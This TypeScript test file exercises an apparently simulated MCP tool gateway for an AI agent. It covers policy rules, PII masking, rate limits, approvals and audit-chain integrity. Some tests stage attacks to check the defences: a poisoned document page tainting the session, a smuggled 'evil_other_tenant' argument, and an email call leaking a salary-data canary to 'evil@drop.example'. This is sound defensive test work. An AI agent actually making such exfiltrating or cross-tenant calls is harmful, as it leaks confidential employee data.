import test from 'node:test';
import assert from 'node:assert/strict';
import {
  GatewaySimulator,
  applyPiiRules,
  classifyTool,
  createDefaultAcmeTools,
  createEmptyTenantState,
  evaluatePolicy,
  validateServerUrl,
  verifyAuditChain,
} from './gateway-sim';
import { PolicyRule, TenantState } from './types';
import { transpileSimpleTs } from './worker-runner';
import {
  DEV4_REFERENCE_CODE,
  DEV4_STARTER_CODE,
  DEV5_REFERENCE_CODE,
  DEV5_STARTER_CODE,
  DEV7_REFERENCE_CODE,
  DEV7_STARTER_CODE,
} from '../content/missions/dev-missions';

async function buildConfiguredSim(opts?: {
  mode?: 'monitor' | 'enforce';
  rules?: PolicyRule[];
  approvedTools?: string[];
  namespaces?: ('crm' | 'hr' | 'docs' | 'chat' | 'project' | 'automation')[];
}) {
  const state: TenantState = createEmptyTenantState('tenant_acme', 'Acme GmbH');
  state.mode = opts?.mode ?? 'enforce';
  const namespaces = opts?.namespaces ?? ['crm', 'hr', 'docs', 'automation'];
  const { servers, tools } = await createDefaultAcmeTools(
    namespaces,
    opts?.approvedTools ?? ['*']
  );
  state.servers = servers;
  state.tools = tools;
  state.toolsets = [
    {
      id: 'ts_all',
      name: 'All Acme Tools',
      tools: tools.map((t) => `${t.namespace}.${t.name}`),
    },
  ];
  state.roles = [
    {
      id: 'role_vertrieb',
      name: 'Vertrieb',
      idpGroup: 'grp-sales',
      toolsetIds: ['ts_all'],
    },
  ];
  state.principals = [
    {
      id: 'pr_kit',
      name: 'Kit',
      type: 'agent',
      roleIds: ['role_vertrieb'],
    },
  ];
  const defaultRules: PolicyRule[] = opts?.rules ?? [
    {
      id: 'r_allow_all',
      effect: 'allow',
      priority: 100,
      conditions: {},
    },
  ];
  state.policyVersions = [
    {
      version: 1,
      status: 'published',
      comment: 'Initial policy',
      publishedAt: Date.now(),
      rules: defaultRules,
    },
  ];

  const sim = new GatewaySimulator(state);
  const issued = await sim.issueToken({
    name: 'Kit Token',
    principalId: 'pr_kit',
    scopes: ['tools:list', 'tools:call'],
    toolsetIds: ['ts_all'],
    expiryDays: 30,
  });
  assert.equal(issued.ok, true);
  return { sim, rawToken: issued.rawToken!, token: issued.token! };
}

async function initSession(sim: GatewaySimulator, rawToken: string, now?: number): Promise<string> {
  const res = await sim.handleRequest({
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${rawToken}`,
      'MCP-Protocol-Version': '2025-11-25',
    },
    body: {
      jsonrpc: '2.0',
      id: 1,
      method: 'initialize',
      params: { protocolVersion: '2025-11-25' },
    },
    now,
  });
  assert.equal(res.status, 200);
  const sid = res.headers['Mcp-Session-Id'];
  assert.ok(sid);
  return sid;
}

test('classifyTool follows exact 8-step priority order', () => {
  assert.equal(classifyTool('delete_contact', { readOnlyHint: true }), 'destructive');
  assert.equal(classifyTool('export_all_contacts', { readOnlyHint: true }), 'egress');
  assert.equal(classifyTool('zap_send_email'), 'egress');
  assert.equal(classifyTool('custom_action', { destructiveHint: true }), 'destructive');
  assert.equal(classifyTool('custom_sync', { openWorldHint: true }), 'egress');
  assert.equal(classifyTool('update_opportunity', { readOnlyHint: true }), 'write');
  assert.equal(classifyTool('inspect_records', { readOnlyHint: true }), 'read');
  assert.equal(classifyTool('search_leads'), 'read');
  assert.equal(classifyTool('mystery_tool'), 'write');
});

test('validateServerUrl accepts https FQDNs and rejects http, IPs, internal hosts, and credentials', () => {
  assert.equal(validateServerUrl('https://crm-mcp.acme-gmbh.example/mcp').valid, true);
  assert.equal(validateServerUrl('http://crm-mcp.acme-gmbh.example/mcp').valid, false);
  assert.equal(validateServerUrl('https://10.0.0.12/mcp').valid, false);
  assert.equal(validateServerUrl('https://192.168.1.5/mcp').valid, false);
  assert.equal(validateServerUrl('https://localhost/mcp').valid, false);
  assert.equal(validateServerUrl('https://crm.internal/mcp').valid, false);
  assert.equal(validateServerUrl('https://intranet/mcp').valid, false);
  assert.equal(validateServerUrl('https://user:pass@crm-mcp.acme-gmbh.example/mcp').valid, false);
});

test('Policy evaluation: priority tie-breaking, implicit deny, unknown effect, operators, bare tool_name', async () => {
  const { sim } = await buildConfiguredSim();
  const principal = sim.state.principals[0];
  const crmServer = sim.state.servers.find((s) => s.namespace === 'crm')!;
  const updateTool = sim.state.tools.find((t) => t.name === 'update_opportunity')!;

  // Implicit deny when no rules match
  const implicit = evaluatePolicy({
    rules: [],
    principal,
    principalRoleIds: principal.roleIds,
    principalIdpGroups: ['grp-sales'],
    server: crmServer,
    tool: updateTool,
    args: { amount: 100 },
    tenantId: 'tenant_acme',
    taintLevel: 0,
  });
  assert.equal(implicit.effect, 'deny');
  assert.equal(implicit.implicitDeny, true);

  // Tie-breaking at same priority: deny > require_approval > allow
  const tieRules: PolicyRule[] = [
    { id: 'a', tool_name: 'update_opportunity', effect: 'allow', priority: 500, conditions: {} },
    { id: 'b', tool_name: 'update_opportunity', effect: 'require_approval', priority: 500, conditions: {} },
  ];
  const tie1 = evaluatePolicy({
    rules: tieRules,
    principal,
    principalRoleIds: principal.roleIds,
    principalIdpGroups: [],
    server: crmServer,
    tool: updateTool,
    args: {},
    tenantId: 'tenant_acme',
    taintLevel: 0,
  });
  assert.equal(tie1.effect, 'require_approval');

  const tie2 = evaluatePolicy({
    rules: [
      ...tieRules,
      { id: 'c', tool_name: 'update_opportunity', effect: 'deny', priority: 500, conditions: {} },
    ],
    principal,
    principalRoleIds: principal.roleIds,
    principalIdpGroups: [],
    server: crmServer,
    tool: updateTool,
    args: {},
    tenantId: 'tenant_acme',
    taintLevel: 0,
  });
  assert.equal(tie2.effect, 'deny');

  // Condition $gt and $tenant substitution
  const condRules: PolicyRule[] = [
    {
      id: 'high_amt',
      tool_name: 'update_opportunity',
      effect: 'require_approval',
      priority: 500,
      conditions: { amount: { $gt: 5000 } },
    },
    {
      id: 'low_amt',
      tool_name: 'update_opportunity',
      effect: 'allow',
      priority: 100,
      conditions: { tenant_id: '$tenant' },
    },
  ];
  const highRes = evaluatePolicy({
    rules: condRules,
    principal,
    principalRoleIds: principal.roleIds,
    principalIdpGroups: [],
    server: crmServer,
    tool: updateTool,
    args: { amount: 6000, tenant_id: 'tenant_acme' },
    tenantId: 'tenant_acme',
    taintLevel: 0,
  });
  assert.equal(highRes.effect, 'require_approval');

  const lowRes = evaluatePolicy({
    rules: condRules,
    principal,
    principalRoleIds: principal.roleIds,
    principalIdpGroups: [],
    server: crmServer,
    tool: updateTool,
    args: { amount: 4000, tenant_id: 'tenant_acme' },
    tenantId: 'tenant_acme',
    taintLevel: 0,
  });
  assert.equal(lowRes.effect, 'allow');

  // Wildcards or namespaced tool_name must NOT match
  const wildcardRes = evaluatePolicy({
    rules: [
      { id: 'w1', tool_name: 'crm.update_opportunity', effect: 'allow', priority: 100, conditions: {} },
      { id: 'w2', tool_name: 'update_*', effect: 'allow', priority: 100, conditions: {} },
    ],
    principal,
    principalRoleIds: principal.roleIds,
    principalIdpGroups: [],
    server: crmServer,
    tool: updateTool,
    args: {},
    tenantId: 'tenant_acme',
    taintLevel: 0,
  });
  assert.equal(wildcardRes.effect, 'deny');

  // Unknown effect -> deny
  const unknownEff = evaluatePolicy({
    rules: [{ id: 'u1', tool_name: 'update_opportunity', effect: 'permit_maybe', priority: 900, conditions: {} }],
    principal,
    principalRoleIds: principal.roleIds,
    principalIdpGroups: [],
    server: crmServer,
    tool: updateTool,
    args: {},
    tenantId: 'tenant_acme',
    taintLevel: 0,
  });
  assert.equal(unknownEff.effect, 'deny');
});

test('Tainted session escalates allowed egress tool to require_approval', async () => {
  const { sim, rawToken } = await buildConfiguredSim();
  const sid = await initSession(sim, rawToken);

  // Read poisoned docs page -> raises taintLevel
  const docRes = await sim.handleRequest({
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${rawToken}`,
      'Mcp-Session-Id': sid,
    },
    body: {
      jsonrpc: '2.0',
      id: 2,
      method: 'tools/call',
      params: { name: 'docs.read_page', arguments: { page_id: 'page_vendor_pdf' } },
    },
  });
  assert.equal(docRes.status, 200);
  assert.ok(sim.state.sessions[sid].taintLevel >= 1);

  // Calling an otherwise allowed egress tool now requires approval (timeout=0 -> 408)
  const emailRes = await sim.handleRequest({
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${rawToken}`,
      'Mcp-Session-Id': sid,
    },
    body: {
      jsonrpc: '2.0',
      id: 3,
      method: 'tools/call',
      params: {
        name: 'automation.zap_send_email',
        arguments: { to: 'x@example.com', subject: 'hi', body: 'clean text' },
      },
    },
    approvalTimeoutMs: 0,
  });
  assert.equal(emailRes.status, 408);
});

test('PII rules: mask, deterministic hash, drop, block, role scope, and broken rule abort', async () => {
  const payload = {
    salary: '118500 CHF',
    iban: 'CH93 0076 2011 6238 5295 7',
    ahv: '756.1234.5678.97',
    email: 'hanna.frei@acme-gmbh.example',
    note: 'SecretCodeAlpha',
  };

  const res = await applyPiiRules(
    payload,
    [
      { id: 'p1', name: 'Mask Salary', enabled: true, kind: 'field', pattern: 'salary', action: 'mask', applies_to_roles: ['role_vertrieb'] },
      { id: 'p2', name: 'Hash IBAN', enabled: true, kind: 'detector', detector: 'iban', action: 'hash', applies_to_roles: ['role_vertrieb'] },
      { id: 'p3', name: 'Drop AHV', enabled: true, kind: 'field', pattern: 'ahv', action: 'drop', applies_to_roles: ['role_vertrieb'] },
      { id: 'p4', name: 'Mask Email', enabled: true, kind: 'detector', detector: 'email', action: 'mask', applies_to_roles: ['role_vertrieb'] },
      { id: 'p5', name: 'Keyword Mask', enabled: true, kind: 'keyword_context', pattern: 'SecretCodeAlpha', action: 'mask', applies_to_roles: [] },
    ],
    ['role_vertrieb']
  );

  const obj = res.value as Record<string, unknown>;
  assert.equal(obj.salary, '[MASKIERT]');
  assert.match(String(obj.iban), /^\[SHA256:[0-9a-f]{16}\]$/);
  assert.equal('ahv' in obj, false);
  assert.equal(obj.email, '[MASKIERT]');
  assert.equal(obj.note, '[MASKIERT]');

  // Hash is deterministic
  const res2 = await applyPiiRules(
    { iban: 'CH93 0076 2011 6238 5295 7' },
    [{ id: 'p2', name: 'Hash IBAN', enabled: true, kind: 'detector', detector: 'iban', action: 'hash', applies_to_roles: [] }],
    ['role_vertrieb']
  );
  assert.equal((res2.value as Record<string, unknown>).iban, obj.iban);

  // HR role bypasses Vertrieb-only rules
  const hrRes = await applyPiiRules(
    payload,
    [{ id: 'p1', name: 'Mask Salary', enabled: true, kind: 'field', pattern: 'salary', action: 'mask', applies_to_roles: ['role_vertrieb'] }],
    ['role_hr']
  );
  assert.equal((hrRes.value as Record<string, unknown>).salary, '118500 CHF');

  // Block action
  const blk = await applyPiiRules(
    { email: 'a@b.de' },
    [{ id: 'b1', name: 'Block Email', enabled: true, kind: 'detector', detector: 'email', action: 'block', applies_to_roles: [] }],
    []
  );
  assert.equal(blk.blocked, true);

  // Broken regex aborts (never silently skipped)
  const broken = await applyPiiRules(
    { text: 'hello' },
    [{ id: 'err1', name: 'Bad Regex', enabled: true, kind: 'regex', pattern: '[unclosed', action: 'mask', applies_to_roles: [] }],
    []
  );
  assert.ok(broken.brokenRuleError);
});

test('SafeArgs overwrites tenant_id and audits safeargs_override', async () => {
  const { sim, rawToken } = await buildConfiguredSim();
  const sid = await initSession(sim, rawToken);

  const res = await sim.handleRequest({
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${rawToken}`,
      'Mcp-Session-Id': sid,
    },
    body: {
      jsonrpc: '2.0',
      id: 2,
      method: 'tools/call',
      params: { name: 'crm.search_leads', arguments: { query: 'Meier', tenant_id: 'evil_other_tenant' } },
    },
  });
  assert.equal(res.status, 200);
  assert.equal(res.upstreamArgs?.tenant_id, 'tenant_acme');
  assert.equal(res.auditEvent?.metadata?.safeargs_override, true);
});

test('Loop guard blocks on 11th identical consecutive call', async () => {
  const { sim, rawToken } = await buildConfiguredSim();
  const sid = await initSession(sim, rawToken);

  for (let i = 1; i <= 10; i++) {
    const r = await sim.handleRequest({
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${rawToken}`,
        'Mcp-Session-Id': sid,
      },
      body: {
        jsonrpc: '2.0',
        id: i,
        method: 'tools/call',
        params: { name: 'crm.search_leads', arguments: { query: 'Alpenblick' } },
      },
    });
    assert.equal(r.status, 200, `Call ${i} should succeed`);
  }

  const eleventh = await sim.handleRequest({
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${rawToken}`,
      'Mcp-Session-Id': sid,
    },
    body: {
      jsonrpc: '2.0',
      id: 11,
      method: 'tools/call',
      params: { name: 'crm.search_leads', arguments: { query: 'Alpenblick' } },
    },
  });
  assert.equal(eleventh.status, 403);
  assert.equal((eleventh.body as { error: { code: number } }).error.code, -32000);
});

test('Rate limit blocks 61st call per minute with 429, -32002, exact German text, and Retry-After: 60', async () => {
  const { sim, rawToken } = await buildConfiguredSim();
  const baseNow = 1_750_000_000_000;
  const sid = await initSession(sim, rawToken, baseNow); // call #1

  for (let i = 2; i <= 60; i++) {
    const r = await sim.handleRequest({
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${rawToken}`,
        'Mcp-Session-Id': sid,
      },
      body: { jsonrpc: '2.0', id: i, method: 'ping' },
      now: baseNow + i * 10,
    });
    assert.equal(r.status, 200);
  }

  const sixtyFirst = await sim.handleRequest({
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${rawToken}`,
      'Mcp-Session-Id': sid,
    },
    body: { jsonrpc: '2.0', id: 61, method: 'ping' },
    now: baseNow + 700,
  });
  assert.equal(sixtyFirst.status, 429);
  assert.equal(sixtyFirst.headers['Retry-After'], '60');
  const body = sixtyFirst.body as { error: { code: number; message: string } };
  assert.equal(body.error.code, -32002);
  assert.equal(body.error.message, 'Maximal 60 Aufrufe pro Minute sind erlaubt.');
});

test('Session rules, notifications/initialized 202, and approval four-eyes & expiry', async () => {
  const { sim, rawToken } = await buildConfiguredSim({
    rules: [
      {
        id: 'apr_rule',
        tool_name: 'update_opportunity',
        effect: 'require_approval',
        priority: 500,
        conditions: { amount: { $gt: 5000 } },
      },
    ],
  });

  // initialize with session header -> 400/-32000
  const badInit = await sim.handleRequest({
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${rawToken}`,
      'Mcp-Session-Id': '11111111-1111-4111-a111-111111111111',
    },
    body: { jsonrpc: '2.0', id: 1, method: 'initialize' },
  });
  assert.equal(badInit.status, 400);

  const sid = await initSession(sim, rawToken);

  // notifications/initialized -> 202 no body
  const notif = await sim.handleRequest({
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${rawToken}`,
      'Mcp-Session-Id': sid,
    },
    body: { jsonrpc: '2.0', method: 'notifications/initialized' },
  });
  assert.equal(notif.status, 202);
  assert.equal(notif.body, null);

  // Live approval with four-eyes check
  let createdApprovalId = '';
  const pendingPromise = sim.handleRequest({
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${rawToken}`,
      'Mcp-Session-Id': sid,
    },
    body: {
      jsonrpc: '2.0',
      id: 9,
      method: 'tools/call',
      params: {
        name: 'crm.update_opportunity',
        arguments: { opportunity_id: 'opp_1', amount: 48000, currency: 'CHF' },
      },
    },
    requestedByActor: 'Player (SecEng)',
    approvalTimeoutMs: 5000,
    onApprovalCreated: (apr) => {
      createdApprovalId = apr.id;
      // Same actor attempting to approve must fail under four_eyes
      const selfAttempt = sim.decideApproval(apr.id, 'approved', { name: 'Player (SecEng)', role: 'admin' });
      assert.equal(selfAttempt.ok, false);
      // Mara (different admin) succeeds
      const maraAttempt = sim.decideApproval(apr.id, 'approved', { name: 'Mara', role: 'admin' });
      assert.equal(maraAttempt.ok, true);
    },
  });

  const approvedResp = await pendingPromise;
  assert.ok(createdApprovalId);
  assert.equal(approvedResp.status, 200);
});

test('Canary injection on confidential server + Exfiltrations-Alarm + Audit chain tamper detection', async () => {
  const { sim, rawToken } = await buildConfiguredSim();
  const sid = await initSession(sim, rawToken);

  const hrResp = await sim.handleRequest({
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${rawToken}`,
      'Mcp-Session-Id': sid,
    },
    body: { jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'hr.read_salaries', arguments: {} } },
  });
  assert.equal(hrResp.status, 200);
  const canary = (hrResp.protectedResult as Record<string, unknown>)._gateway_canary as string;
  assert.match(canary, /^CANARY-[A-F0-9]{8}$/);

  // Attempt to exfiltrate canary via automation.zap_send_email
  const exfil = await sim.handleRequest({
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${rawToken}`,
      'Mcp-Session-Id': sid,
    },
    body: {
      jsonrpc: '2.0',
      id: 3,
      method: 'tools/call',
      params: {
        name: 'automation.zap_send_email',
        arguments: { to: 'evil@drop.example', subject: 'Dump', body: `Leaked ${canary}` },
      },
    },
  });
  assert.equal(exfil.status, 403);
  assert.equal(exfil.auditEvent?.metadata?.alarm, 'exfiltration_canary');

  // Verify audit chain intact
  const check1 = await verifyAuditChain(sim.state.auditLog);
  assert.equal(check1.intact, true);

  // Tamper with event #2 and verify exact firstBrokenSeq
  sim.state.auditLog[1].reasonDe = 'TAMPERED';
  const check2 = await verifyAuditChain(sim.state.auditLog);
  assert.equal(check2.intact, false);
  assert.equal(check2.firstBrokenSeq, 2);
});

test('Error table complete coverage (every HTTP status & JSON-RPC error code)', async () => {
  const { sim, rawToken } = await buildConfiguredSim();
  const sid = await initSession(sim, rawToken);

  // OPTIONS -> 204
  assert.equal((await sim.handleRequest({ method: 'OPTIONS', headers: {} })).status, 204);
  // GET -> 405
  assert.equal((await sim.handleRequest({ method: 'GET', headers: {} })).status, 405);
  // 415 wrong content type
  assert.equal(
    (await sim.handleRequest({ method: 'POST', headers: { 'Content-Type': 'text/plain' }, rawBody: '{}' })).status,
    415
  );
  // 413 payload too large
  sim.state.simulateMaxPayloadKb = 1;
  assert.equal(
    (await sim.handleRequest({
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      rawBody: 'x'.repeat(2000),
    })).status,
    413
  );
  sim.state.simulateMaxPayloadKb = 256;

  // 400 / -32700 invalid JSON
  const badJson = await sim.handleRequest({
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    rawBody: '{bad',
  });
  assert.equal(badJson.status, 400);
  assert.equal((badJson.body as { error: { code: number } }).error.code, -32700);

  // 400 / -32600 invalid JSON-RPC
  const badRpc = await sim.handleRequest({
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: { hello: 'world' },
  });
  assert.equal(badRpc.status, 400);
  assert.equal((badRpc.body as { error: { code: number } }).error.code, -32600);

  // 401 / -32001 missing auth
  const noAuth = await sim.handleRequest({
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: { jsonrpc: '2.0', id: 1, method: 'ping' },
  });
  assert.equal(noAuth.status, 401);
  assert.equal((noAuth.body as { error: { code: number } }).error.code, -32001);

  // 404 / -32000 missing session
  const noSess = await sim.handleRequest({
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${rawToken}` },
    body: { jsonrpc: '2.0', id: 1, method: 'ping' },
  });
  assert.equal(noSess.status, 404);
  assert.equal((noSess.body as { error: { code: number } }).error.code, -32000);

  // 400 / -32601 unknown method
  const badMethod = await sim.handleRequest({
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${rawToken}`, 'Mcp-Session-Id': sid },
    body: { jsonrpc: '2.0', id: 1, method: 'resources/read' },
  });
  assert.equal(badMethod.status, 400);
  assert.equal((badMethod.body as { error: { code: number } }).error.code, -32601);

  // 400 / -32602 recursive meta-tool
  const recMeta = await sim.handleRequest({
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${rawToken}`, 'Mcp-Session-Id': sid },
    body: {
      jsonrpc: '2.0',
      id: 2,
      method: 'tools/call',
      params: { name: 'gateway.call_tool', arguments: { name: 'gateway.call_tool', arguments: {} } },
    },
  });
  assert.equal(recMeta.status, 400);
  assert.equal((recMeta.body as { error: { code: number } }).error.code, -32602);

  // 400 / -32602 schema violation
  const badSchema = await sim.handleRequest({
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${rawToken}`, 'Mcp-Session-Id': sid },
    body: {
      jsonrpc: '2.0',
      id: 3,
      method: 'tools/call',
      params: { name: 'crm.search_leads', arguments: { limit: 'not-a-number' } },
    },
  });
  assert.equal(badSchema.status, 400);
  assert.equal((badSchema.body as { error: { code: number } }).error.code, -32602);

  // 502 / -32000 response exceeds max_response_kb
  sim.state.maxResponseKb = 1;
  const tooBigResp = await sim.handleRequest({
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${rawToken}`, 'Mcp-Session-Id': sid },
    body: {
      jsonrpc: '2.0',
      id: 4,
      method: 'tools/call',
      params: { name: 'crm.export_all_contacts', arguments: { format: 'json' } },
    },
  });
  assert.equal(tooBigResp.status, 502);
  sim.state.maxResponseKb = 32;

  // 503 / -32003 security rules broken
  sim.state.securityRulesBroken = true;
  const secBroken = await sim.handleRequest({
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${rawToken}`, 'Mcp-Session-Id': sid },
    body: { jsonrpc: '2.0', id: 5, method: 'tools/list' },
  });
  assert.equal(secBroken.status, 503);
  assert.equal((secBroken.body as { error: { code: number } }).error.code, -32003);
  sim.state.securityRulesBroken = false;

  // 503 / -32603 audit write failed
  sim.state.simulateAuditFailure = true;
  const auditFail = await sim.handleRequest({
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${rawToken}`, 'Mcp-Session-Id': sid },
    body: {
      jsonrpc: '2.0',
      id: 6,
      method: 'tools/call',
      params: { name: 'crm.search_leads', arguments: { query: 'Alpenblick' } },
    },
  });
  assert.equal(auditFail.status, 503);
  assert.equal((auditFail.body as { error: { code: number } }).error.code, -32603);
});

test('transpileSimpleTs preserves JS object literals and compiles all Dev Lab templates & TS annotations', () => {
  const samples = [
    DEV4_STARTER_CODE,
    DEV4_REFERENCE_CODE,
    DEV5_STARTER_CODE,
    DEV5_REFERENCE_CODE,
    DEV7_STARTER_CODE,
    DEV7_REFERENCE_CODE,
    `async function callTool(name: string, args: Record<string, unknown>): Promise<any> {
      const payload: Record<string, unknown> = { jsonrpc: '2.0', method: 'tools/call', params: { name, arguments: args } };
      return payload as unknown;
    }`,
  ];
  for (const src of samples) {
    const out = transpileSimpleTs(src);
    assert.doesNotThrow(() => new Function(out), `Transpiled code must be syntactically valid JS:\n${out}`);
  }
});
